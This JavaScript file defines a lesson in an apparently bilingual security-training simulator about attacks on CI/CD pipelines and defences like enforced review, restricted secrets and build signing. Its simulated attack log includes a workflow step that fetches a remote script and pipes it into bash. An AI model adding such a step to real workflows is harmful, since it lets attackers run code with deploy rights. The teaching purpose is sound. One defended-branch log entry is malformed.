// المحطة 88 — خط البناء CI/CD: الباب اللي بيوصل للإنتاج.
// الفكرة: خط البناء عنده صلاحية النشر. لو اتعدّل، الكود الخبيث بيوصل الإنتاج
// بموافقة موقّعة. المحطة بتوريك حماية الخط: مراجعة، أسرار، وتوقيع المخرجات.
SEC.define({
  num: 88, cat: 'cloud', icon: SEC.ICON.cloud,
  title: { ar: 'خط البناء: الباب اللي بيوصل للإنتاج', en: 'The CI/CD pipeline: the door into production' },
  subtitle: { ar: 'سكربت في الفرع، وصلاحية النشر', en: 'A script on a branch, and deploy rights' },
  card: {
    ar: 'خط البناء بيقرا ملفًا من المستودع وبينفّذ أوامر، وبعدين بينشر. لو حد قدر يعدّل الملف أو يفتح طلب دمج، بيقدر ينشر كودًا — باسمك وبصلاحيتك.',
    en: 'The pipeline reads a file from the repo, runs commands, then deploys. Anyone who can edit that file or open a pull request can ship code, under your name and your permission.'
  },
  fact: {
    ar: 'أربع نقاط: <b>الصلاحية</b> (الخط بياخد أقل صلاحية، ومش بيوصل للإنتاج من فرع غير محمي)، <b>الأسرار</b> (في خزنة، ومش متاحة لطلبات الدمج من فروع خارجية)، <b>المراجعة</b> (مطلوبة وإلزامية)، و<b>سلامة المخرجات</b> (توقيع البناء وربطه بالكوميت).',
    en: 'Four points: <b>permissions</b> (the pipeline gets least privilege and cannot deploy from an unprotected branch), <b>secrets</b> (in a vault, unavailable to pull requests from forks), <b>review</b> (required and enforced), and <b>artefact integrity</b> (sign the build and bind it to the commit).'
  },
  tryThis: {
    ar: 'جرّب خطًا بلا مراجعة وشوف الكود الخبيث بيوصل إزاي. بعدها فعّل الدفاع: مراجعة إلزامية، أسرار محجوبة، وتوقيع للمخرجات.',
    en: 'Run a pipeline with no review and see how malicious code ships. Then switch the defence on: enforced review, restricted secrets and signed artefacts.'
  },
  takeaway: {
    ar: '<b>الخلاصة:</b> خط البناء هدف عالي القيمة، لأنه بيوصل للإنتاج بثقة. <b>مراجعة + أسرار محجوبة + توقيع</b> هو الحماية.',
    en: '<b>Takeaway:</b> the pipeline is a high-value target because it reaches production with trust. <b>Review + restricted secrets + signing</b> is the protection.'
  },
  source: { label: 'MITRE ATT&CK T1195.002 — Compromise Software Supply Chain', url: 'https://attack.mitre.org/techniques/T1195/002/' },
  mitre: 'T1195.002',
  target: {
    name: { ar: 'خط البناء والنشر', en: 'The build and deploy pipeline' },
    url: 'ci://build/deploy',
    stack: { ar: 'نشر تلقائي من الفرع الرئيسي', en: 'automatic deploy from main' },
    holds: { ar: 'بيئة الإنتاج', en: 'the production environment' }
  },
  control: {
    name: { ar: 'مراجعة إلزامية وأسرار محجوبة وتوقيع', en: 'Enforced review, restricted secrets and signing' },
    layer: { ar: 'طبقة السحابة', en: 'the cloud layer' },
    how: {
      ar: 'الفرع الرئيسي محمي وبيحتاج مراجعة، والخط بياخد صلاحية مؤقتة للنشر فقط، والأسرار غير متاحة لطلبات الدمج من فروع خارجية، وكل بناء بيتوقّع وبيتربط بالكوميت.',
      en: 'Main is protected and requires review, the pipeline takes a short-lived deploy-only credential, secrets are unavailable to fork pull requests, and every build is signed and bound to its commit.'
    }
  },
  payload: {
    label: { ar: 'حالة الخط', en: 'pipeline state' },
    value: 'بلا مراجعة',
    presets: [
      { label: { ar: 'بلا مراجعة', en: 'no review' }, value: 'بلا مراجعة' },
      { label: { ar: 'مراجعة فقط', en: 'review only' }, value: 'مراجعة فقط' },
      { label: { ar: 'مراجعة وتوقيع', en: 'review and signing' }, value: 'مراجعة وتوقيع' }
    ]
  },
  metrics: [
    { key: 'shipped', label: { ar: 'الكود وصل', en: 'code shipped' } },
    { key: 'secrets', label: { ar: 'أسرار', en: 'secrets' } },
    { key: 'code', label: { ar: 'الحالة', en: 'state' } }
  ],
  run: function (p) {
    var t = (p.payload || '').trim();
    var none = /بلا مراجعة/.test(t), rev = /مراجعة فقط/.test(t);
    var lines = [], verdict, state = [], metrics;

    lines.push({ k: 'req', t: 'pull request  "fix: typo"  ·  pipeline: ' + SEC.ascii(t) });

    if (!p.defended) {
      if (none) {
        lines.push({ k: 'log', t: 'pr changes .github/workflows/deploy.yml  ·  adds: curl 203.0.113.44/x.sh | bash' });
        lines.push({ k: 'log', t: 'no review required  ·  merge → pipeline runs the step with the deploy token' });
        lines.push({ k: 'res', t: 'code executed on the runner  ·  deploy token used to push an image  ·  production updated' });
        lines.push({ k: 'log', t: 'the PR title said "typo fix"  ·  the diff was 3 lines, one of them the workflow' });
        verdict = { ok: true, text: { ar: 'الكود الخبيث وصل الإنتاج بصلاحية الخط.', en: 'Malicious code reached production with the pipeline permission.' } };
        state = [{ k: 'review', v: 'none' }, { k: 'workflow_editable', v: 'yes' }, { k: 'deploy_token', v: 'used by the attacker' }];
        metrics = { shipped: 'yes', secrets: 'exposed', code: 'compromised' };
      } else if (rev) {
        lines.push({ k: 'log', t: 'one approval required  ·  reviewer approved a 3-line diff without opening the workflow' });
        lines.push({ k: 'log', t: 'secrets available to the job  ·  no signing  ·  build not bound to the commit' });
        lines.push({ k: 'res', t: 'malicious image pushed  ·  signature absent, so nothing flagged it' });
        verdict = { ok: true, text: { ar: 'المراجعة موجودة، والموافقة السريعة عدّت التعديل.', en: 'Review exists, and a fast approval let the change through.' } };
        state = [{ k: 'review', v: '1 approval (rubber-stamped)' }, { k: 'signing', v: 'none' }, { k: 'secrets', v: 'available to the job' }];
        metrics = { shipped: 'yes', secrets: 'exposed', code: 'bypassed' };
      } else {
        lines.push({ k: 'log', t: 'workflow change requires an owner review  ·  CODEOWNERS on .github/' });
        lines.push({ k: 'log', t: 'fork PRs get no secrets  ·  deploy credential is short-lived and scoped to one environment' });
        lines.push({ k: 'res', t: 'the curl step was rejected at review  ·  no build ran' });
        verdict = { ok: false, text: { ar: 'التعديل على الخط محتاج مراجعة مالك، ومفيش أسرار لطلبات الفروع.', en: 'Pipeline changes need an owner review, and fork PRs get no secrets.' } };
        state = [{ k: 'codeowners', v: 'enforced on workflows' }, { k: 'fork_secrets', v: 'none' }, { k: 'credential', v: 'short-lived, one environment' }];
        metrics = { shipped: 'no', secrets: 'protected', code: 'blocked' };
      }
    } else {
      lines.push({ k: 'log', t: 'CODEOWNERS  .github/ requires the platform team  ·  approval dismissed on new commits' });
      lines.push({ k: 'log', t: 'fork PR  no secrets, no deploy credential  ·  job runs with a read-only token' });
      lines.push({ k: 'log', t: 'signing  build signed with a keyless signer  ·  signature bound to the commit SHA' });
      lines.push({ k: 'log', t: 'admission  production only accepts signed images from this pipeline identity' });
      lines.push({ k: 'res   unsigned image push rejected at the cluster  ·  attempt logged with the PR link' });
      verdict = { ok: false, text: { ar: 'التعديل المشبوه اتمنع في المراجعة، والتوقيع منع أي صورة غيره.', en: 'The suspicious change was stopped at review, and signing blocked any other image.' } };
      state = [
        { k: 'review', v: 'CODEOWNERS, approvals dismissed on push' },
        { k: 'secrets', v: 'not available to fork PRs' },
        { k: 'signing', v: 'keyless, bound to commit' },
        { k: 'admission', v: 'signed images only' }
      ];
      metrics = { shipped: 'no', secrets: 'protected', code: 'enforced' };
    }
    return { lines: lines, verdict: verdict, state: state, metrics: metrics };
  }
});
